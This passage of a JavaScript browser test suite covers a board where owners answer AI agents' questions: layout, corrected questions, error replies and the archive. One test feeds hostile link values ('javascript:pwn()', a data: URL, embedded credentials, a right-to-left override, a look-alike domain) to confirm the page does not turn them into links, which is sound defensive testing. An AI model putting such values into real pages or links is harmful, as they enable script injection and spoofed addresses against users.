      await seconds(0.1);
      assert(await page.get(`${card(id)}.querySelector("textarea").getBoundingClientRect().bottom <= ${bar}.top`), `${id} is written under it`);
    }
    // A phone leaves the page as long as it was and lays the keyboard over it, and so over the zone.
    await page.get(`{
      Object.defineProperty(visualViewport, "height", { value: 400, configurable: true });
      visualViewport.dispatchEvent(new Event("resize"));
    }`);
    assert(await page.get(`Math.round(${bar}.bottom) === innerHeight`), "it takes room from what is written");
    assert.equal(await page.get(SEND), "Send 3 answers");
    return page;
  },

  async "the zone is one row in every state at 375 and 320 px, and nothing of the page is in it"() {
    const ids = Array.from({ length: 15 }, (_, at) => `n${at + 1}`);
    const page = await show(ids, { phone: true });
    const rows = async (state) => {
      for (const width of [320, 375]) {
        await size(page, width);
        await oneRow(page, `${state}, ${width} px`);
      }
    };
    await rows("nothing prepared");
    for (const id of ids) await page.get(`${card(id)}.querySelector("input[value=a]").click()`);
    await byItself(page);
    assert.equal(await page.get(SEND), "Send 15 answers");
    await rows("all prepared");
    await tap(page, "send-self");
    assert.equal(await page.get(POPUP), true);
    await rows("the popup open");
    await tap(page, "send-self");

    const poll = await holdBoard(page);
    await poll.hold();
    for (const id of ids.slice(12)) await push(id, { options: SWAPPED });
    await sendAll(page);
    await page.until("three are refused", `${TOLD} === "3 not sent"`);
    await rows("three refused");
    poll.release();
    await page.until("the corrections show", tagged("n15", "Check it first"));
    for (const id of ids.slice(0, 12)) await page.get(`${card(id)}.querySelector("input[value=b]").click()`);
    assert.deepEqual([await page.get(TOLD), await page.get(SEND)], ["3 not sent", "Send 12 answers"]);
    assert.equal(await page.get(`Boolean(document.getElementById("send-auto").offsetParent)`), true);
    await rows("the longest words");

    // At each place of the page a finger in the zone meets the zone, and at the end all of the page is above it.
    const met = await page.get(`(() => {
      const zone = document.getElementById("sending");
      const page = [];
      for (let y = 0; y < document.documentElement.scrollHeight; y += 41) {
        scrollTo(0, y);
        for (let x = 2; x < innerWidth; x += 12)
          for (const up of [2, 28, 55]) if (!zone.contains(document.elementFromPoint(x, innerHeight - up))) page.push([y, x, up]);
      }
      return page;
    })()`);
    assert.deepEqual(met, [], "the page is in the zone");
    await page.get("scrollTo(0, document.documentElement.scrollHeight)");
    assert(await page.get(`document.getElementById("session").getBoundingClientRect().bottom <= ${ZONE}.top`), "the page ends under it");
    // What a keyboard gets to is scrolled clear of it, forwards and backwards; of a text field its first line.
    await open(page, "n5");
    const under = await page.get(`(() => {
      const all = [...document.querySelectorAll("header button, #open button, #open input, #open textarea, #session button")].filter((n) => n.offsetParent);
      const under = [];
      for (const way of [all, [...all].reverse()]) for (const node of way) {
        node.focus();
        const { top, bottom } = node.getBoundingClientRect();
        if ((node.type === "textarea" ? top + 34 : bottom) > ${ZONE}.top) under.push(node.innerText || node.type);
      }
      return under;
    })()`);
    assert.deepEqual(under, [], "it has the focus and is under the zone");
    // Each further line is clear of it too, up to the field's own margin.
    const deep = `${card("n5")}.querySelector("textarea").getBoundingClientRect().bottom - ${ZONE}.top`;
    await page.get(`document.activeElement.blur(); scrollBy(0, ${deep} - 20); ${card("n5")}.querySelector("textarea").focus()`);
    for (const line of ["one", "\ntwo", "\nthree", "\nfour"]) await page.type(line);
    await seconds(0.1);
    assert(await page.get(`${deep} <= 11`), "the last line is written under the zone");
    return page;
  },

  async "the first choice moves nothing"() {
    const page = await show(["one"], { phone: true });
    const place = `[${listed("one")}.offsetHeight, ${card("one")}.querySelector("textarea").getBoundingClientRect().top, document.documentElement.scrollHeight, ${ZONE}.top]`;
    const before = await page.get(place);
    await page.get(`${card("one")}.querySelector("input[value=a]").click()`);
    assert.equal(await page.get(SEND), "Send 1 answer");
    assert.deepEqual(await page.get(place), before);
    assert(await page.get(tagged("one", "Ready")));
    return page;
  },

  async "the option is behind the small button for pointer, keyboard and finger, which shows whether it is on"() {
    const page = await show(["one", "two"]);
    await size(page, 1280);
    await prepare(page, "one", "a");
    const named = async () => (await page.spoken()).filter((n) => n.role === "button" && n.name.startsWith("Auto:")).map(({ name, expanded }) => [name, expanded]);
    const auto = `Boolean(document.getElementById("send-auto").offsetParent)`;
    assert.deepEqual(await named(), [["Auto: send by itself, off", false]]);
    assert.equal(await page.get(auto), false);

    // The pointer: over the big button nothing opens, and on the way into the popup it stays.
    await pointAt(page, await middle(page, "send-all"));
    assert.equal(await page.get(POPUP), false);
    const from = await middle(page, "send-self");
    await pointAt(page, from);
    await page.until("it opens", POPUP);
    assert.equal((await named())[0][1], true);
    assert(await page.get(`document.getElementById("send-how").getBoundingClientRect().bottom <= document.getElementById("send-both").getBoundingClientRect().top`), "it covers the button");
    const to = await middle(page, "by-itself");
    for (let step = 1; step <= 6; step++) {
      await pointAt(page, { x: from.x + ((to.x - from.x) * step) / 6, y: from.y + ((to.y - from.y) * step) / 6 });
      await seconds(0.05);
    }
    await seconds(0.6);
    assert.equal(await page.get(POPUP), true, "it closes on the way");
    for (const type of ["mousePressed", "mouseReleased"]) await page.send("Input.dispatchMouseEvent", { type, ...to, button: "left", clickCount: 1 });
    await pointAt(page, { x: 5, y: 300 });
    await page.until("it closes behind the pointer", `!${POPUP}`);
    assert.deepEqual(await named(), [["Auto: send by itself, on", false]]);
    assert.equal(await page.get(auto), true, "only its colour shows that it is on");

    // The keyboard.
    await page.get(`document.getElementById("send-all").focus()`);
    await page.press("Tab");
    assert.deepEqual([await page.get("document.activeElement.id"), await page.get(POPUP)], ["send-self", true]);
    await page.press("Escape");
    assert.deepEqual([await page.get("document.activeElement.id"), await page.get(POPUP)], ["send-self", false]);
    await page.press("Enter");
    assert.equal(await page.get(POPUP), true);
    await page.press("Tab", "Space");
    assert.deepEqual([await page.get("document.activeElement.id"), await page.get(POPUP)], ["by-itself", true]);
    await page.press("Escape");
    assert.deepEqual([await page.get("document.activeElement.id"), await page.get(POPUP)], ["send-self", false], "the focus is lost");
    assert.deepEqual(await named(), [["Auto: send by itself, off", false]]);
    assert.equal(await page.get(auto), false);
    await page.press("Enter", "Enter");
    assert.equal(await page.get(POPUP), false, "a second press doesn't close it");
    assert.equal(sendings(page), 0);
    await page.close();

    // The finger, on a phone.
    const phone = await show(["one"], { phone: true });
    await tap(phone, "send-self");
    assert.equal(await phone.get(POPUP), true);
    assert(await phone.get(`(() => {
      const { left, right, top, bottom } = document.getElementById("send-how").getBoundingClientRect();
      return left >= 0 && right <= innerWidth && top >= 0 && bottom <= ${ZONE}.top;
    })()`), "it is off the screen or over the zone");
    await tap(phone, "by-itself");
    assert.deepEqual([await phone.get(POPUP), await phone.get("wanted")], [true, true]);
    await tapAt(phone, { x: 4, y: 300 });
    assert.equal(await phone.get(POPUP), false, "a tap beside it doesn't close it");
    assert.equal(await phone.get(auto), true);
    await tap(phone, "send-self");
    await tap(phone, "send-self");
    assert.equal(await phone.get(POPUP), false, "a second tap doesn't close it");
    return phone;
  },

  async "from 760 px the control closes the column of the answer, with a box for what wasn't sent"() {
    const page = await show(["fine", "marked", "closed"]);
    await size(page, 759);
    await oneRow(page, "759 px");
    await size(page, 760);
    const beside = `[...document.querySelectorAll("#sending > *")].filter((n) => n.offsetParent).every((n) => {
      const { left, right, top, bottom } = n.getBoundingClientRect();
      const answer = document.querySelector(".card:not([hidden]) .answer").getBoundingClientRect();
      return left >= answer.left && right <= document.documentElement.clientWidth && (n.id === "send-how" || top >= answer.bottom) && top >= 0 && bottom <= innerHeight;
    })`;
    assert.equal(await page.get(beside), true, "it is over the ask or off the screen");

    await prepare(page, "marked", "a");
    await push("marked", { options: SWAPPED });
    await page.get("document.activeElement.blur()");
    await page.until("the box says so", `${TOLD} === "1 not counted: question changed"`);
    await press(page, "send-unchecked");
    assert.equal(await page.focused(), "Checked, keep it");

    const poll = await holdBoard(page);
    await poll.hold();
    await prepare(page, "fine", "a");
    await prepare(page, "closed", "a");
    await board("withdraw", { id: "closed" });
    await sendAll(page);
    await page.until("it is named with the reason", `${TOLD} === "Not sent: Title closed The agent has closed this ask. 1 not counted: question changed"`);
    poll.release();
    await page.until("the board was read", `${SEND} === "1 answer sent"`);
    await press(page, "send-self");
    assert.equal(await page.get(POPUP), true);
    assert.equal(await page.get(beside), true, "the box is over the ask, or the popup off the screen");
    await page.press("Escape");

    // One that went, was written on and then corrected has to be checked too.
    await prepare(page, "fine", null, "and a note");
    await push("fine", { options: SWAPPED });
    await page.get("document.activeElement.blur()");
    await page.until("it is counted", `${TOLD} === "Not sent: Title closed The agent has closed this ask. 2 not counted: question changed"`);

    // A narrower window: the same in the zone's few words.
    await size(page, 759);
    await oneRow(page, "with three to check, 759 px");
    assert.equal(await page.get(TOLD), "3 to check");
    await size(page, 760);
    await page.get(`[...document.querySelectorAll("#sent-not button")].find((b) => b.innerText === "Title closed").click()`);
    assert.match(await page.focused(), /^Title closed/);
    await page.get(`document.getElementById("sent-close").focus()`);
    await page.press("Enter");
    assert.equal(await page.get(TOLD), "2 not counted: question changed");
    assert.equal(await page.get("document.activeElement.id"), "send-all", "the focus is lost");
    return page;
  },

  // ---- a question that changes ----

  async "what the owner prepared before a correction waits until they have checked it, also over a reload"() {
    const page = await show(["one", "two"], { phone: true });
    await prepare(page, "one", "a", "only the small on");
    await push("one", { options: SWAPPED });
    await page.until("the card says so", says("one", CHANGED));
    assert.deepEqual(await page.get(oldParts("one")), [`the option “Remove them all”; when you chose it, it said “Keep”`, "your note"]);
    assert(await page.get(`Boolean(${card("one")}.querySelector("[role=alert] ul"))`), "a screen reader isn't told");
    assert(await page.get(says("one", "It isn't sent until you have checked what you marked.")));
    assert.equal(await page.get("document.documentElement.scrollWidth"), 375, "scrolls sideways");
    // The end of a word that the correction came into is no look at the new text.
    await page.type("es");
    await sendAll(page);
    await page.load();
    await page.until("it is still there after a reload", `${card("one")} && ${note("one")} === "only the small ones"`);
    assert.equal(await page.get(`${card("one")}.querySelector("input:checked").value`), "a");
    assert.deepEqual(await page.get(oldParts("one")), [`the option “Remove them all”; when you chose it, it said “Keep”`, "your note"]);
    assert.equal(await page.get(isReady("one")), false);
    assert.equal(await answerTo("one"), null, "the old choice went out with the new text");

    // An option chosen now is for the new text. The note isn't checked by that.
    await page.get(`${card("one")}.querySelector("input[value=b]").click()`);
    assert.deepEqual(await page.get(oldParts("one")), ["your note"]);
    assert.equal(await page.get(isReady("one")), false);
    await click(page, "one", "Checked, keep it");
    assert.deepEqual(await page.get(oldParts("one")), []);
    assert(await page.get(says("one", "Kept, and not sent yet.")));
    assert.equal(await page.focused(), "Next ask");
    assert.equal(await answerTo("one"), null);
    await sendAll(page);
    await page.until("it is sent", tagged("one", "Answered: Keep"));
    const { choice, note: words, askVersion } = await answerTo("one");
    assert.deepEqual([choice, words, askVersion], ["b", "only the small ones", 2]);
    return page;
  },

  async "a correction with nothing prepared shows the new text and asks for nothing"() {
    const page = await show(["one"]);
    await prepare(page, "one", null, "x");
    await page.press("Backspace");
    await push("one", { options: SWAPPED });
    await page.until("the correction shows", says("one", "Remove them all"));
    assert.deepEqual(await page.get(oldParts("one")), []);
    assert.equal(await page.get(`${card("one")}.querySelector("input:checked")`), null);
    await answer(page, "one", "b", "words");
    await page.until("it is sent at once", tagged("one", "Answered: Keep"));
    return page;
  },

  async "an answer on its way when the ask is corrected is refused, kept, and can be removed and brought back"() {
    const page = await show(["one", "two"]);
    const poll = await holdBoard(page);
    await poll.hold();
    await prepare(page, "one", "a", "my words");
    for (const id of ["one", "two"]) await push(id, { options: SWAPPED });
    await sendAll(page);
    await page.until("it is refused", says("one", "The question has changed since you opened it. Your answer was not saved. Read it again."));
    assert.equal(await page.get(note("one")), "my words");
    await open(page, "two");
    await click(page, "two", "Later");
    await page.until("so is \"later\"", says("two", "The question has changed since you opened it. Your answer was not saved."));
    poll.release();
    await page.until("the new text shows", says("two", "Remove them all"));
    await open(page, "one");
    await page.until("and in the other one", says("one", CHANGED));
    assert(await page.get(says("one", "Your answer was not saved.")));
    assert.equal(await page.get(says("one", "since you opened it")), false, "it says the same twice");
    assert.equal(await page.get(isReady("one")), false);
    for (const id of ["one", "two"]) assert.equal(await answerTo(id), null, "the board took it");

    // Nothing is left to say about "later" once another device has answered.
    await open(page, "two");
    await sendAnswer("two", { choice: "b" });
    await page.until("the other answer shows", `${tagged("two", "Answered: Keep")} && !${says("two", "Your answer was not saved.")}`);

    await page.until("the page leads on from it", expanded("one"));
    await page.get("ledAt = -Infinity; 0");
    await click(page, "one", "Remove all");
    const form = `[${card("one")}.querySelector("input:checked")?.value ?? null, ${note("one")}]`;
    assert.deepEqual(await page.get(form), [null, ""]);
    assert.equal(await page.focused(), "Undo");
    await page.press("Enter");
    assert.deepEqual(await page.get(form), ["a", "my words"]);
    assert.deepEqual(await page.get(oldParts("one")), ["the option “Remove them all”; when you chose it, it said “Keep”", "your note"]);
    await click(page, "one", "Checked, keep it");
    await sendAll(page);
    await page.until("it is sent", tagged("one", "Answered: Remove them all"));
    assert.deepEqual([(await answerTo("one")).choice, (await answerTo("one")).note], ["a", "my words"]);
    return page;
  },

  async "an option that a correction took away can't be kept, the note beside it can"() {
    const page = await show(["one", "two"]);
    await prepare(page, "one", "b", "my words");
    await prepare(page, "two", "b");
    for (const id of ["one", "two"]) await push(id, { options: OPTIONS.slice(0, 1) });
    const gone = "the option “Remove” is no longer there: choose another one";
    await page.until("it says so", says("two", gone));
    assert.equal(await page.get(`Boolean(${button("two", "Checked")})`), false, "there is nothing to keep");
    await open(page, "one");
    assert(await page.get(says("one", gone)));
    // Writing on doesn't make the lost option go unseen.
    await page.get(`${card("one")}.querySelector("textarea").focus()`);
    await page.type(", all of them");
    assert.deepEqual(await page.get(oldParts("one")), [gone, "your note"]);
    await click(page, "one", "Checked, keep only the note");
    await sendAll(page);
    await page.until("it is sent", tagged("one", "Answered in your own words"));
    assert.equal((await answerTo("one")).choice, null);
    await page.get(`${card("two")}.querySelector("input[value=a]").click()`);
    assert.deepEqual(await page.get(oldParts("two")), []);
    await sendAll(page);
    await page.until("it is sent", tagged("two", "Answered: Keep"));
    return page;
  },

  async "an earlier answer isn't sent again for a corrected ask unchecked, and \"later\" leaves it here"() {
    const page = await show(["one", "two"]);
    await answer(page, "one", "a", "my words");
    await page.until("it is sent", tagged("one", "Answered: Keep"));
    await push("one", { options: SWAPPED });
    await open(page, "one");
    await page.until("the card says so", says("one", "The question has changed since your answer. The agent sees that it is for an older one."));
    assert.deepEqual(await page.get(oldParts("one")), ["the option “Remove them all”; when you chose it, it said “Keep”", "your note"]);
    assert.equal(await page.get(isReady("one")), false);
    await page.load();
    await page.until("the board shows", card("one"));
    await open(page, "one");
    assert.deepEqual(await page.get(oldParts("one")), ["the option you chose, which now says “Remove them all”", "your note"]);
    // Settling and reopening move the ask's version, and change nothing of what the owner sees.
    await click(page, "one", "Checked, keep it");
    assert(await page.get(tagged("one", "Ready")));
    await page.load();
    await page.until("that it was checked outlives a reload", `${card("one")} && ${SEND} === "Send 1 answer"`);
    await sendAll(page);
    await page.until("it is sent", tagged("one", "Answered: Remove them all"));
    await open(page, "one");
    await board("settle", { id: "one" });
    await page.until("it is settled", `${expanded("two")} && ${tagged("one", "Answered: Remove them all")}`);
    await reopenElsewhere("one");
    await page.until("it is open", tagged("one", "Reopened"));
    await open(page, "one");
    assert.deepEqual(await page.get(oldParts("one")), []);
    await push("one");
    await page.until("the reopened one is corrected", `${oldParts("one")}.length === 2`);
    assert.equal(await page.get(isReady("one")), false);

    await prepare(page, "two", "b", "half a thought");
    await push("two", { options: SWAPPED });
    await page.until("the card says so", says("two", CHANGED));
    await click(page, "two", "Later");
    await page.until("it is put off", tagged("two", "Later"));
    const { choice, note: words } = await answerTo("two");
    assert.deepEqual([choice, words], ["later", ""], "an old note went along");
    await page.load();
    await page.until("the board shows", card("two"));
    assert.equal(await page.get(note("two")), "half a thought");
    assert.deepEqual(await page.get(oldParts("two")), ["the option “Keep”; when you chose it, it said “Remove”", "your note"]);
    return page;
  },

  async "an ask that was corrected after its answer ends without naming an option the owner never saw"() {
    const page = await show(["one"]);
    await answer(page, "one", "a");
    await page.until("it is sent", tagged("one", "Answered: Keep"));
    await open(page, "one");
    await push("one", { options: SWAPPED });
    await board("settle", { id: "one" });
    // The page has led on from it, and the owner goes back.
    await page.until("it has ended", `opened === null && byId("led").innerText.startsWith("Title one: ")`);
    await open(page, "one");
    const marked = (root) => `Boolean(${root}.querySelector("input:checked"))`;
    await page.until("it is taken on", says("one", "Taken on by the agent"));
    assert(await page.get(tagged("one", "Answered before the question changed")));
    assert.equal(await page.get(marked(card("one"))), false, "the card marks it");
    await go(page, "#archive");
    await page.until("the table shows", TITLES);
    assert.equal((await page.get(cells("one")))[1], "Answered before the question changed");
    await go(page, "#archive/one");
    const entry = `document.getElementById("archive-entry")`;
    await page.until("the ask shows", `${entry}.innerText.includes("Answer: given before the question changed.")`);
    assert.equal(await page.get(marked(entry)), false, "the archive marks it");
    return page;
  },

  async "a page from before versions is told to reload, and its text is there after that"() {
    const page = await show(["same", "other"]);
    // What such a page sends and keeps.
    await page.get(`{
      const now = window.fetch;
      window.fetch = (path, options = {}) => {
        const body = JSON.parse(options.body ?? "{}");
        for (const answer of Object.values(body.answers ?? {})) delete answer.askVersion;
        return now(path, options.body ? { ...options, body: JSON.stringify(body) } : options);
      };
    }`);
    for (const id of ["same", "other"]) await prepare(page, id, "a", `text for ${id}`);
    await sendAll(page);
    await page.until("the reply is there", "!busy");
    await open(page, "same");
    await page.until("it says what to do", says("same", "Your answer was not saved. Reload the page and try again."));
    assert.equal(await answerTo("same"), null);
    await page.get(`{
      const kept = JSON.parse(sessionStorage.getItem("keelboard.drafts.1"));
      for (const [, draft] of kept) { delete draft.at; delete draft.ask.version; }
      sessionStorage.setItem("keelboard.drafts.1", JSON.stringify(kept));
    }`);
    await visit(page, true);
    await push("other", { options: SWAPPED });
    await page.load();
    await page.until("the text is there", `${card("same")} && ${note("same")} === "text for same" && ${note("other")} === "text for other"`);
    assert.deepEqual(await page.get(oldParts("same")), []);
    assert.deepEqual(await page.get(oldParts("other")), ["the option “Remove them all”; when you chose it, it said “Keep”", "your note"]);
    await sendAll(page);
    await page.until("it is sent", tagged("same", "Answered: Keep"));
    return page;
  },

  async "a question that another board holds under the same id gets no answer meant for the old one"() {
    const ids = ["replaced", "unwanted"];
    base = await board("fresh");
    for (const id of ids) await push(id);
    const page = await openTab();
    let release;
    const held = new Promise((done) => (release = done));
    let polls = 0;
    await page.intercept(`${base}/api/board*`, () => (polls++ ? held : null));
    await page.load();
    await page.until("the asks show", card("unwanted"));
    await board("replace");
    for (const id of ids) await push(id, { createdAt: T2, question: "Another question?" });

    await sendRefused(page, "replaced", "The agent has replaced this ask with a new question. Your answer was not saved.");
    await open(page, "unwanted");
    await page.get(`${part("unwanted", "remove")}.click(); ${part("unwanted", "remove")}.click()`);
    await page.until("the removal is explained", says("unwanted", "with a new question. Nothing was removed."));

    release(null);
    await page.until("the new questions show", `document.querySelectorAll(".card").length === 4`);
    // The old one has the same title, and stands with those that have ended.
    const openOld = (id) => page.get(`[...document.querySelectorAll("#list-ended button")].find((b) => b.innerText.includes("Title ${id}")).click()`);
    await openOld("replaced");
    assert(await page.get(`document.querySelector(".card:not([hidden])").innerText.includes("text for replaced")`), "the text is lost");
    for (const id of ids) {
      await openOld(id);
      await page.get(`[...document.querySelectorAll(".card:not([hidden]) button")].find((b) => b.innerText === "Dismiss").click()`);
      await open(page, id);
      assert(await page.get(says(id, "Another question?")));
      assert.equal(await page.get(note(id)), "", "the old text went to the new question");
      assert.equal(await answerTo(id), null);
    }
    return page;
  },

  async "a reply the page didn't expect breaks nothing and is no answer"() {
    const page = await show(["one"]);
    let reply;
    await page.intercept(`${base}/api/answers`, () => reply);
    const json = (status, code) => ({ status, body: JSON.stringify({ code, message: "for a developer" }) });
    const plain = (status, body, type = "text/plain") => ({ status, type, body });
    const cases = [
      [json(503, "busy"), "The board is busy. Your answer was not saved. Try again in a moment."],
      [json(503, "stopping"), "The board is stopping. Your answer was not saved. Try again in a moment."],
      [json(403, "needs_passkey"), "This ask needs your passkey, and this board can't check one yet. Your answer was not saved."],
      [json(507, "disk_full"), "The board's disk is full. Your answer was not saved."],
      [json(413, "too_big"), "Your text is too long. Your answer was not saved. Shorten it and send again."],
      [json(500, "internal"), "Something went wrong on the board. Its log says what. Your answer was not saved."],
      [json(400, "constructor"), "The board didn't accept this. Your answer was not saved."],
      [plain(421, "host not allowed\n"), "The board didn't accept this. Your answer was not saved."],
      [plain(403, "origin not allowed\n"), "The board didn't accept this. Your answer was not saved."],
      [plain(502, "<h1>Bad gateway</h1>", "text/html"), "The board didn't accept this. Your answer was not saved."],
      [plain(200, "<h1>Sign in to this network</h1>", "text/html"), "The board didn't accept this. Your answer was not saved."],
      ["lost", "Not sent. Your text is kept. Send it again."],
    ];
    await page.get(`${card("one")}.querySelector("textarea").focus()`);
    await page.type("words");
    for (const [given, told] of cases) {
      reply = given;
      await page.get(`${card("one")}.querySelector("[role=alert]").textContent = ""`);
      await sendAll(page);
      await page.until(`it says ${told}`, says("one", told));
      assert.equal(await page.get(note("one")), "words");
      assert.equal(await page.get(SEND), "Send 1 answer");
      assert(!(await page.get(shows("for a developer"))));
    }
    assert.equal(await answerTo("one"), null);
    return page;
  },

  async "an answer whose reply was lost shows as answered, and one from another device doesn't take the text"() {
    const page = await show(["one", "two"]);
    await page.intercept(`${base}/api/answers`, async ({ postData }) => {
      await sendAnswer("one", JSON.parse(postData).answers.one);
      return "lost";
    });
    await answer(page, "one", "b", "saved after all");
    await page.until("the board's word counts", `${tagged("one", "Answered: Remove")} && ${shows("1 answer sent: Title one.")}`);
    assert.equal(await page.get(shows("Not sent")), false);

    // Neither was it saved if another device has put the ask off, or has taken the older answer away with it.
    for (const id of ["three", "four"]) await push(id);
    await sendAnswer("four", { choice: "a" });
    await page.until("both are there", `${card("three")} && ${tagged("four", "Answered: Keep")}`);
    const elsewhere = { three: () => sendAnswer("three", { choice: "later", note: "the same" }), four: () => board("remove", { id: "four" }) };
    for (const [id, change] of Object.entries(elsewhere)) {
      await page.intercept(`${base}/api/answers`, async () => {
        await change();
        return "lost";
      });
      await answer(page, id, id === "four" ? "b" : null, "the same");
      await page.until(`the page says that ${id} wasn't sent`, `document.getElementById("sent-not").textContent.includes("Title ${id}")`);
      assert.equal(await page.get(shows(`1 answer sent: Title ${id}.`)), false);
    }
    assert.deepEqual(page.problems.filter((text) => text.includes("TypeError")), []);

    await open(page, "two");
    await page.get(`${card("two")}.querySelector("textarea").focus()`);
    await page.type("still writing");
    await sendAnswer("two", { choice: "a" });
    await page.until("the other answer shows", says("two", "You have answered this somewhere else meanwhile, and sending replaces that."));
    assert.equal(await page.get(note("two")), "still writing");
    // The option may say something else now, or be gone.
    await push("two", { options: OPTIONS.slice(1), recommended: null });
    await page.until("the text has to be checked", tagged("two", "Check it first"));
    // The agent acts on it at once: what was being written can no longer be sent, and says so.
    await board("settle", { id: "two" });
    await page.until("the close is explained", says("two", "The agent has taken your earlier answer on. Your text was not sent. To send it, reopen the ask in the archive."));
    assert(await page.get(says("two", "still writing")));
    return page;
  },

  // ---- what becomes of an answer ----

  async "the owner sees whether an agent listens, before sending and right after"() {
    const page = await show(["one", "two", "three"]);
    const [eng, product] = [await agentOf("engineering"), await agentOf("product")];
    await page.until("nobody listens", says("one", NOBODY));
    await product.listen();
    const first = await eng.listen();
    await page.until("one listens", says("one", LISTENS));
    // The buttons stay where they are while what stands below them changes.
    const send = `Math.round(${button("one", "Next ask")}.getBoundingClientRect().top)`;
    const before = await page.get(send);
    first.hangUp();
    await page.until("it has hung up, and another role's agent doesn't count", says("one", NOBODY));
    assert.equal(await page.get(send), before);

    await answer(page, "one", "b");
    await page.until("it is sent", tagged("one", "Answered: Remove"));
    assert.equal(await page.get(expanded("two")), true, "the next one doesn't open");
    await open(page, "one");
    await page.until("nobody listens", says("one", "Sent. No agent is listening, so your answer waits here. Tell your agent to read the board."));
    assert.match(await page.get(`document.getElementById("announcer").textContent`), /^1 answer sent: Title one\. Sent\. No agent is listening/);
    assert.equal(await page.get(says("one", "fetched")), false);
    await eng.inbox();
    await page.until("a plain look is enough to fetch it", says("one", "Sent. An agent fetched it just now and hasn't taken it on yet."));

    const second = await eng.listen();
    await open(page, "two");
    await page.until("one listens", says("two", LISTENS));
    await answer(page, "two", "a");
    await page.until("it is sent", tagged("two", "Answered: Keep"));
    await open(page, "two");
    await page.until("it is fetched", says("two", "Sent. An agent fetched it just now"));
    assert.equal((await second.heard).asks.length, 2);
    await open(page, "three");
    await page.until("and gone with it", says("three", NOBODY));
    // Changed since: the agent has the answer before.
    await open(page, "two");
    await page.get(`${card("two")}.querySelector("input[value=b]").click()`);
    await sendAll(page);
    await page.until("it is sent", tagged("two", "Answered: Remove"));
    await open(page, "two");
    await page.until("the new one waits", says("two", "Sent. No agent is listening"));
    await open(page, "three");
    await click(page, "three", "Later");
    await page.until("it is put off", tagged("three", "Later"));
    await open(page, "three");
    assert.equal(await page.get(says("three", "Sent.")), false, "\"later\" reaches no agent");
    return page;
  },

  async "a board that has just started says that it doesn't know, until a listener is back"() {
    const page = await show(["one"]);
    const agent = await agentOf("engineering");
    await agent.listen();
    await page.until("one listens", says("one", LISTENS));
    await board("just-started");
    await page.until("the connection is lost", shows("No connection."));
    assert(await page.get(says("one", LISTENS)), "it says something new without knowing it");
    await board("start");
    const unknown = "The board has just started and doesn't know yet whether an agent is listening.";
    await page.until("it says so at once", says("one", unknown));
    assert.equal(await page.get(shows("No connection.")), false);
    await agent.listen();
    await page.until("it is back", says("one", LISTENS));
    return page;
  },

  async "a settled ask says that it was taken on, links the record, and leaves the open asks when the owner comes back"() {
    const page = await show(["one", "two", "three"], { phone: true });
    await answer(page, "one", "b", "after spring");
    await page.until("it is sent", tagged("one", "Answered: Remove"));
    await open(page, "two");
    await page.get(`${card("two")}.querySelector("textarea").focus({ preventScroll: true })`);
    const before = await top(page, "two");
    await board("settle", { id: "one", record: "https://example.org/issues/7#note-2" });
    await page.until("it stands with those that have ended", `${listed("one")}.closest("ul").id === "list-ended"`);
    assert(Math.abs(await top(page, "two") - before) <= 1, "the ask in use has moved");
    assert(await page.get(expanded("two")));
    await open(page, "one");
    assert(await page.get(says("one", "Taken on by the agent just now")));
    for (const words of ["The board doesn't hear when the work is done.", "Where the agent wrote it down: https://example.org/issues/7#note-2"]) {
      assert(await page.get(says("one", words)), words);
    }
    const link = await page.get(`(({ href, target, rel, textContent }) => ({ href, target, rel, textContent }))(${card("one")}.querySelector("a[href]"))`);
    const address = "https://example.org/issues/7#note-2";
    assert.deepEqual(link, { href: address, target: "_blank", rel: "noopener noreferrer", textContent: address });
    assert.equal(await page.get(COUNT), "Archive 1");
    assert.equal(await page.get("document.documentElement.scrollWidth"), 375, "scrolls sideways");
    // One that another browser removes doesn't vanish under the owner's eyes either.
    await open(page, "three");
    await board("remove", { id: "three" });
    await page.until("it says so", `${expanded("two")} && ${tagged("three", "Removed")} && byId("led").innerText === "Title three: Removed by you just now"`);

    await comeBack(page);
    await page.until("they are in the archive only", `!${card("one")} && !${card("three")}`);
    assert.equal(await page.get(`Boolean(${card("two")})`), true);
    // Of those that ended while the page was away nothing is announced as new.
    await visit(page, true);
    await settled("four");
    await visit(page, false);
    await page.until("the count goes up", `${COUNT} === "Archive 3"`);
    assert.equal(await page.get(`document.getElementById("announcer").textContent.includes("Title four")`), false);
    return page;
  },

  async "only a whole https address to somewhere else becomes a link"() {
    const plain = await board("fresh");
    base = await httpsInFrontOf(plain);
    const own = `${base}/#kbd_${"0".repeat(64)}`;
    const texts = [
      "docs/log.md", "javascript:pwn()", "data:text/html,x", "http://example.org/", "//example.org/", "https://",
      "https://board@example.org/", "https://user:pass@example.org/", "see https://example.org/", "https://example.org/ and more",
      "https://exa\tmple.org/", "https://\u202Eexample.org/", own, own.replace("board.test", "BOARD.test"), `blob:${base}/x`,
    ].map((record) => [record, null]);
    // The link shows what the browser makes of it, so a letter that only looks like another one is seen.
    const records = [...texts, ["https://EXAMPLE.org/a", "https://example.org/a"], ["https://ex\u0430mple.org/", "https://xn--exmple-4nf.org/"]];
    base = plain;
    for (const [i, [record]] of records.entries()) await settled(`n${i}`, { record });
    base = new URL(own).origin;
    const page = await openTab();
    page.url = `${base}/#archive`;
    await page.load();
    await page.until("the asks are there", `${ROWS}.length === ${records.length}`);
    for (const [i, [record, address]] of records.entries()) {
      const shown = await page.get(`(({ textContent, firstElementChild }) => [textContent, firstElementChild.href ?? null])(${ROWS}
        .find((r) => r.querySelector(".title").textContent === "Title n${i}").querySelector("[data-part=recordText]"))`);
      assert.deepEqual(shown, [address ?? record, address], record);
    }
    return page;
  },

  async "the archive shows what was decided, when and where it was written down, for a screen reader too"() {
    base = await board("fresh");
    await settled("chosen", { record: "docs/log.md", note: "only the small ones" });
    await push("own");
    await sendAnswer("own", { choice: null, note: "neither of them" });
    await board("settle", { id: "own" });
    for (const id of ["withdrawn", "unseen", "seen", "open"]) await push(id);
    await board("withdraw", { id: "withdrawn", reason: "It was decided elsewhere." });
    for (const id of ["unseen", "seen"]) await board("remove", { id });
    await board("settle", { id: "seen" });
    const page = await openTab();
    await page.load();
    await page.until("the open one shows", card("open"));
    assert.equal(await page.get(`document.querySelectorAll(".card").length`), 1, "an ended ask is with the open ones");
    assert.equal(await page.get(COUNT), "Archive 5");
    await page.tabTo("Archive");
    await page.press("Enter");
    await page.until("the table shows", `${ROWS}.length === 5 && ${TITLES}`);
    assert.equal(await page.focused(), "Archive");
    assert.equal(await page.get("location.hash"), "#archive");
    assert.match(await page.get("document.title"), /^Archive · /);
    assert.equal(await page.get(`Boolean(${card("open")}.offsetParent)`), false);
